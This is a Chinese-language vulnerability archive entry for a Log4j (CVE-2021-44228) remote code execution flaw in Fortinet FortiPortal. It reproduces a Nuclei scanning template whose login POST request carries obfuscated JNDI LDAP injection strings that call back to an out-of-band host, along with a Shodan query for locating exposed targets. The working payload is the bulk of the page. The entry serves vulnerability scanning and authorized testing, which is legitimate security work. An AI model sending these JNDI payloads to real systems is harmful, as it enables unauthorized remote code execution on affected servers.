---
title: 'fortiportal-log4j-rce: FortiPortal - Remote Code Execution (Apache Log4j)'
cve: ''
severity: 高危
type: ''
vendor: fortinet
product: FortiPortal
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/fortiportal-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/UnHxzC_MFX91VvDNBwFfS7pBUbp3PBwJijBcZjA2BxbIVhp-zAqnhkpcE-bK4TFyOTgBnHnTFN_31UvSycH6rRjC15j9BXX74aQRBiZeF-1UPIxV2M-ocw
references:
- https://pentest-tools.com/vulnerabilities-exploits/fortiportal-remote-code-execution-apache-log4j_22836
- https://fortiguard.fortinet.com/threat-signal-report/4335
- https://www.fortinet.com/blog/psirt-blogs/apache-log4j-vulnerability
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/fortiportal-log4j-rce.yaml
- https://fortiguard.fortinet.com/outbreak-alert/log4j2-vulnerability
- https://www.fortiguard.com/encyclopedia/endpoint-vuln/4595
---

# fortiportal-log4j-rce: FortiPortal - Remote Code Execution (Apache Log4j)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/UnHxzC_MFX91VvDNBwFfS7pBUbp3PBwJijBcZjA2BxbIVhp-zAqnhkpcE-bK4TFyOTgBnHnTFN_31UvSycH6rRjC15j9BXX74aQRBiZeF-1UPIxV2M-ocw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：FortiPortal
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

FortiPortal is susceptible to Log4j JNDI remote code execution. FortiPortal provides comprehensive security management and analytics within a multi-tenant, multi-tier management framework.

## PoC

```yaml
id: fortiportal-log4j-rce

info:
  name: FortiPortal - Remote Code Execution (Apache Log4j)
  author: shaikhyaser
  severity: critical
  description: |
    FortiPortal is susceptible to Log4j JNDI remote code execution. FortiPortal provides comprehensive security management and analytics within a multi-tenant, multi-tier management framework.
  reference:
    - https://www.fortiguard.com/psirt/FG-IR-21-245
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-44228
    cwe-id: CWE-77,CWE-502
    cpe: cpe:2.3:a:fortinet:fortiportal:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    shodan-query: html:"FortiPortal"
    product: fortiportal
    vendor: fortinet
  tags: cve,cve2021,rce,jndi,log4j,fortiportal,oast,kev,vuln
variables:
  rand1: '{{rand_int(111, 999)}}'
  rand2: '{{rand_int(111, 999)}}'
  str: "{{rand_base(5)}}"

http:
  - raw:
      - |
        POST /fpc/login/ HTTP/1.1
        Host: {{Hostname}}
        Origin: {{RootURL}}
        Accept: application/json, text/plain, */*
        Referer: {{RootURL}}/fpc/app/login
        Content-Type: application/json

        {"username":"${jndi:ldap://${:-{{rand1}}}${:-{{rand2}}}.${hostName}.username.{{interactsh-url}}/{{str}}}","password":"{{str}}","isAdmin":false,"locale":"${jndi:ldap://${:-{{rand1}}}${:-{{rand2}}}.${hostName}.username.{{interactsh-url}}/{{str}}}"}

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: regex
        part: interactsh_request
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

    extractors:
      - type: kval
        kval:
          - interactsh_ip

      - type: regex
        part: interactsh_request
        group: 2
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

      - type: regex
        part: interactsh_request
        group: 1
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'
# digest: 4a0a00473045022100eb93cfd64109ecf1d6f18d4edacaf88bf373c203beeda02098352748449fb8f10220676a82fc730b1f6932ca094624f939b25516e3f4853a18b760f6549748c9e3cf:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_fortiportal-log4j-rce-fortiportal-remote-code-execution-apache-log4j.yaml`](../../pocs/2025/2025_fortiportal-log4j-rce-fortiportal-remote-code-execution-apache-log4j.yaml)


## 参考链接

- https://pentest-tools.com/vulnerabilities-exploits/fortiportal-remote-code-execution-apache-log4j_22836
- https://fortiguard.fortinet.com/threat-signal-report/4335
- https://www.fortinet.com/blog/psirt-blogs/apache-log4j-vulnerability
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/fortiportal-log4j-rce.yaml
- https://fortiguard.fortinet.com/outbreak-alert/log4j2-vulnerability
- https://www.fortiguard.com/encyclopedia/endpoint-vuln/4595
